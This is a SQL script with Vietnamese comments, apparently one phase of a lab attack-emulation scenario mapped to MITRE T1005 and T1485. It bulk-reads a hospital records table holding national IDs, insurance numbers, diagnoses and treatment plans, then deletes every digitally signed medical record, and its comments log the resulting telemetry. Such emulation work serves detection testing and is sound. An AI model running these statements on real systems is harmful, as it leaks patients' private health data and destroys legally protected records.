-- abuse_svc_his_read_delete_emr.sql - Kich ban 3, pha P4 (doc hang loat + xoa benh an). Lab co lap. MITRE: T1005, T1485.
-- Tien de: phien da o quyen sysadmin (P2, guide §7.3). Thu tu chay: P3 -> file nay (P4) -> P5; chay khi audit con bat.
-- Telemetry: 33205 SELECT ca bang, 33205 DELETE ho so da ky (vuot DENY).

SELECT SYSUTCDATETIME() AS P4_BatDau;
GO


-- P4a: doc toan bo bang (T1005).
SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen, ChanDoanICD10, PhacDoDieuTri
FROM HIS_ClinicDB.dbo.HoSoBenhAn;
GO

-- P4b: xoa benh an da ky so (T1485). Dieu 7 khoan 10 Luat 15/2023/QH15 cam tay xoa, sua chua lam sai lech ho so benh an.
DELETE FROM HIS_ClinicDB.dbo.HoSoBenhAn
WHERE DaKySoTT13 = 1;
GO
-- Cho 1 giay de moc KetThuc khong trung moc BatDau neu may chay qua nhanh.
WAITFOR DELAY '00:00:01';
GO

SELECT SYSUTCDATETIME() AS P4_KetThuc;
GO